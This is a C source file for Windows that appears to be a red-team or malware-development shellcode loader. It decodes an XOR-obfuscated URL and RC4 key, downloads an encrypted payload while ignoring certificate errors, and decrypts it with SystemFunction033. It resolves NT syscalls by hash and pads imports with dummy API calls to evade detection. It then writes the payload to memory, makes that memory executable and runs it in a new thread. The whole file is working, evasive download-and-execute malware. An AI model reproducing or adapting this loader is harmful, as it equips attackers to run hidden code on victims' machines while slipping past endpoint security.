#include <windows.h>
#include <winternl.h>
#include <stdlib.h>
#include <stdio.h>
#include <wininet.h>
#include <string.h>
#include "get-ntdll.h"

#pragma comment(lib, "wininet.lib")

typedef NTSTATUS(WINAPI* _SystemFunction033)(struct ustring*, struct ustring*);
struct ustring { DWORD Length; DWORD MaximumLength; PVOID Buffer; };

#define XOR_KEY 0x5A

// Replace Your url
static const wchar_t enc_url[] = {
    0x0032, 0x002E, 0x002E, 0x002A, 0x0060, 0x0075, 0x0075, 0x006B, 0x0063, 0x0068, 0x0074, 0x006B, 0x006C, 0x0062, 0x0074, 0x006A, 0x0074, 0x006B, 0x006A, 0x006E, 0x0060, 0x0068, 0x0068, 0x0068, 0x0068, 0x0075, 0x003B, 0x003D, 0x003F, 0x0034, 0x002E, 0x0074, 0x0038, 0x0033, 0x0034, 0x0000
};

// Replace XOR Key
static const unsigned char k[] = {
    0x09, 0x2F, 0x2A, 0x69, 0x69, 0x69, 0x08, 0x09, 0x2E, 0x28, 0x6A, 0x34, 0x3D, 0x11, 0x69, 0x69, 0x69, 0x23
};

__declspec(noinline)
static void xor_decode_wstr(wchar_t* out, size_t cap,
    const wchar_t* in, unsigned char k) {
    volatile wchar_t* vout = out;
    volatile const wchar_t* vin = in;
    size_t i = 0;
    for (; vin[i] && i + 1 < cap; ++i)
        vout[i] = (wchar_t)(vin[i] ^ k);
    vout[i] = 0;
}

__declspec(noinline)
static void xor_decode_bytes(unsigned char* out, const unsigned char* in,
    size_t len, unsigned char k) {
    volatile unsigned char* vout = out;
    volatile const unsigned char* vin = in;
    for (size_t i = 0; i < len; ++i)
        vout[i] = (unsigned char)(vin[i] ^ k);
}

/* ============================================== */

__declspec(noinline)
static int __cdecl _build_seed(void)
{
    const int sec = (__TIME__[6] - '0') * 10 + (__TIME__[7] - '0');
    const int min = (__TIME__[3] - '0') * 10 + (__TIME__[4] - '0');
    const int hr = (__TIME__[0] - '0') * 10 + (__TIME__[1] - '0');
    const int tag = __LINE__ + __COUNTER__;
    return (hr * 3600 + min * 60 + sec) - 0x1F40000 - tag;
}

__declspec(noinline)
static void* __cdecl _reserve_seed_slot(void** out_slot)
{
    void* mem = HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, 0x40);
    if (mem == NULL)
        return NULL;
    *(volatile int*)mem = _build_seed() % 0xFF;
    *out_slot = mem;
    return mem;
}

__declspec(noinline)
VOID _warmup_ui_imports(void)
{
    void* slot = NULL;
    volatile int* probe = (volatile int*)_reserve_seed_slot(&slot);

    if (probe != NULL && *probe > 0x100)
    {
        volatile BOOL         s_bool = 0;
        volatile DWORD        s_dw = 0;
        volatile LONG_PTR     s_ptr = 0;
        volatile ATOM         s_atom = 0;
        volatile int          s_int = 0;
        volatile LCID         s_lcid = 0;

        s_bool = WriteConsoleA(NULL, NULL, 0, NULL, NULL);
        s_dw = SetCriticalSectionSpinCount(NULL, 0);
        s_dw = GetWindowContextHelpId(NULL);
        s_ptr = GetWindowLongPtrW(NULL, 0);
        s_atom = RegisterClassW(NULL);
        s_bool = IsWindowVisible(NULL);
        s_lcid = ConvertDefaultLocale(0);
        s_int = MultiByteToWideChar(0, 0, NULL, 0, NULL, 0);
        s_bool = IsDialogMessageW(NULL, NULL);
        s_bool = SetConsoleTitleA(NULL);

        (void)s_bool; (void)s_dw; (void)s_ptr;
        (void)s_atom; (void)s_int; (void)s_lcid;
    }

    if (slot != NULL)
        HeapFree(GetProcessHeap(), 0, slot);
}

BOOL GetPayloadFromUrl(LPCWSTR szUrl, PBYTE* pPayloadBytes, SIZE_T* sPayloadSize) {

    BOOL        bSTATE = TRUE;
    HINTERNET   hInternet = NULL;
    HINTERNET   hInternetFile = NULL;
    DWORD       dwBytesRead = 0;

    PBYTE       pBytes = NULL;
    SIZE_T      sSize = 0;

    hInternet = InternetOpenW(
        L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        L"(KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36",
        INTERNET_OPEN_TYPE_PRECONFIG,
        NULL,
        NULL,
        0);
    if (hInternet == NULL) {
        printf("[!] InternetOpenW Failed With Error : %d\n", GetLastError());
        bSTATE = FALSE; goto _EndOfFunction;
    }

    hInternetFile = InternetOpenUrlW(
        hInternet,
        szUrl,
        NULL,
        0,
        INTERNET_FLAG_HYPERLINK |
        INTERNET_FLAG_IGNORE_CERT_DATE_INVALID |
        INTERNET_FLAG_IGNORE_CERT_CN_INVALID |
        INTERNET_FLAG_NO_UI |
        INTERNET_FLAG_NO_CACHE_WRITE,
        0);
    if (hInternetFile == NULL) {
        printf("[!] InternetOpenUrlW Failed With Error : %d\n", GetLastError());
        bSTATE = FALSE; goto _EndOfFunction;
    }

    pBytes = (PBYTE)LocalAlloc(LPTR, 99327); // <- your shellcode bytes 
    if (pBytes == NULL) {
        bSTATE = FALSE; goto _EndOfFunction;
    }

    while (sSize < 99327) {    // <- your shellcode bytes 
        DWORD dwChunk = 0;
        BOOL ok = InternetReadFile(
            hInternetFile,
            pBytes + sSize,
            (DWORD)(99327 - sSize),  // <- your shellcode bytes 
            &dwChunk);

        if (!ok) {
            printf("[!] InternetReadFile Failed With Error : %d\n", GetLastError());
            bSTATE = FALSE; goto _EndOfFunction;
        }
        if (dwChunk == 0)
            break;

        sSize += dwChunk;
    }

    printf("[+] Downloaded %llu bytes\n", (unsigned long long)sSize);

    *pPayloadBytes = pBytes;
    *sPayloadSize = sSize;

_EndOfFunction:
    if (hInternetFile) InternetCloseHandle(hInternetFile);
    if (hInternet)     InternetCloseHandle(hInternet);
    if (!bSTATE && pBytes) LocalFree(pBytes);
    return bSTATE;
}

int main(void) {
    typedef NTSTATUS(NTAPI* fnNtAllocateVirtualMemory)(
        HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG);
    typedef NTSTATUS(NTAPI* fnNtProtectVirtualMemory)(
        HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);
    typedef NTSTATUS(NTAPI* fnNtCreateThreadEx)(
        PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES, HANDLE,
        PVOID, PVOID, ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);
    typedef NTSTATUS(NTAPI* fnNtWaitForSingleObject)(
        HANDLE, BOOLEAN, PLARGE_INTEGER);
    typedef NTSTATUS(NTAPI* fnNtClose)(HANDLE);

    fnNtAllocateVirtualMemory pNtAllocate =
        (fnNtAllocateVirtualMemory)GetNtdllProcByHash(0xD7F121CA);

    fnNtProtectVirtualMemory pNtProtect =
        (fnNtProtectVirtualMemory)GetNtdllProcByHash(0x82970AA5);

    fnNtCreateThreadEx pNtCreateThreadEx =
        (fnNtCreateThreadEx)GetNtdllProcByHash(0x1D745429);

    fnNtWaitForSingleObject pNtWait =
        (fnNtWaitForSingleObject)GetNtdllProcByHash(0xBE6F99F8);

    fnNtClose pNtClose =
        (fnNtClose)GetNtdllProcByHash(0xC138B182);

    if (!pNtAllocate || !pNtProtect || !pNtCreateThreadEx || !pNtWait || !pNtClose) {
        printf("[!] Failed to resolve Nt* by hash\n");
        return -1;
    }

    printf("[+] NtAllocateVirtualMemory Imported!\n[+] NtProtectVirtualMemory Imported!\n[+] NtCreateThreadEx\n[+] NtWaitForSingleObject\n[+] NtClose\n");

    PVOID ex_mem;
    BOOL rv;
    HANDLE th;
    DWORD oldprotect = 0;
    PBYTE  pPayload = NULL;
    SIZE_T sPayloadSize = 0;

    _warmup_ui_imports();

    /* === XOR: decode URL + RC4 key === */
    wchar_t url[256];
    xor_decode_wstr(url, 256, enc_url, XOR_KEY);

    unsigned char rc4_key[sizeof(k)];
    xor_decode_bytes(rc4_key, k, sizeof(k), XOR_KEY);

    if (!GetPayloadFromUrl(url, &pPayload, &sPayloadSize)) {
        SecureZeroMemory(url, sizeof(url));
        SecureZeroMemory(rc4_key, sizeof(rc4_key));
        return 1;
    }
    SecureZeroMemory(url, sizeof(url));

    printf("[+] Got %llu bytes at 0x%p\n",
        (unsigned long long)sPayloadSize, pPayload);

    HMODULE hAdvapi32 = LoadLibraryA("advapi32.dll");
    _SystemFunction033 SF033 =
        (_SystemFunction033)GetProcAddress(hAdvapi32, "SystemFunction033");
    if (!SF033) {
        SecureZeroMemory(rc4_key, sizeof(rc4_key));
        printf("[-] SystemFunction033 not found\n");
        return 1;
    }

    struct ustring data = {
        .Buffer = pPayload,
        .Length = (DWORD)sPayloadSize,
        .MaximumLength = (DWORD)sPayloadSize,
    };
    DWORD klen = (DWORD)sizeof(k);
    struct ustring k = { klen, klen, rc4_key };

    NTSTATUS st = SF033(&data, &k);
    SecureZeroMemory(rc4_key, sizeof(rc4_key));
    if (st != 0) {
        printf("[-] SF033 failed: 0x%08X\n", st);
        return 1;
    }

    printf("[+] first bytes after decrypt: %02x %02x %02x %02x\n",
        pPayload[0], pPayload[1], pPayload[2], pPayload[3]);

    printf("Press Enter to continue...\n");
    getchar();

    PVOID  baseAddress = NULL;
    SIZE_T regionSize = sPayloadSize;

    st = pNtAllocate((HANDLE)-1, &baseAddress, 0, &regionSize,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (st != 0) {
        printf("[-] NtAllocateVirtualMemory failed: 0x%08X\n", st);
        fflush(stdout);
        return 1;
    }
    ex_mem = baseAddress;
    printf("%-20s : 0x%-016p\n", "[+] VirtualMemory Address :", ex_mem);
    fflush(stdout);

    RtlMoveMemory(ex_mem, pPayload, sPayloadSize);

    ULONG oldProtect = 0;
    SIZE_T protectSize = sPayloadSize;
    PVOID  protectBase = ex_mem;

    printf("[.] pNtProtect = %p\n", (void*)pNtProtect);
    fflush(stdout);
    if (!pNtProtect) {
        printf("[-] pNtProtect is NULL (resolve failed)\n");
        fflush(stdout);
        return 1;
    }

    NTSTATUS pv = 0;
    __try {
        pv = pNtProtect((HANDLE)-1, &protectBase, &protectSize,
            PAGE_EXECUTE_READ, &oldProtect);
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        printf("[!] NtProtectVirtualMemory CRASHED: 0x%08X\n",
            GetExceptionCode());
        fflush(stdout);
        return 1;
    }

    if (pv != 0) {
        printf("[-] NtProtectVirtualMemory failed: 0x%08X\n", pv);
        fflush(stdout);
        return 1;
    }
    printf("[+] NtProtect OK (RX)\n");
    fflush(stdout);

    printf("\nPress Enter to continue...\n");
    fflush(stdout);
    getchar();

    HANDLE hThread = NULL;
    NTSTATUS ff = pNtCreateThreadEx(&hThread, THREAD_ALL_ACCESS, NULL, (HANDLE)-1,
        ex_mem, NULL, 0, 0x100000, 0x100000, 0, NULL);

    if (ff != 0 || hThread == NULL) {
        printf("[!] NtCreateThreadEx failed: 0x%08X (hThread=%p)\n",
            ff, hThread);
        fflush(stdout);
        return 1;
    }
    printf("[+] Thread created: %p\n", hThread);
    fflush(stdout);

    printf("[.] Waiting for thread (this will block while shellcode runs)...\n");
    fflush(stdout);

    pNtWait(hThread, FALSE, NULL);
    printf("[.] Waiting...\n"); fflush(stdout);
    NTSTATUS wt = pNtWait(hThread, FALSE, NULL);
    printf("[+] pNtWait returned: 0x%08X\n", wt); fflush(stdout);
    pNtClose(hThread);

    LocalFree(pPayload);
    return 0;
}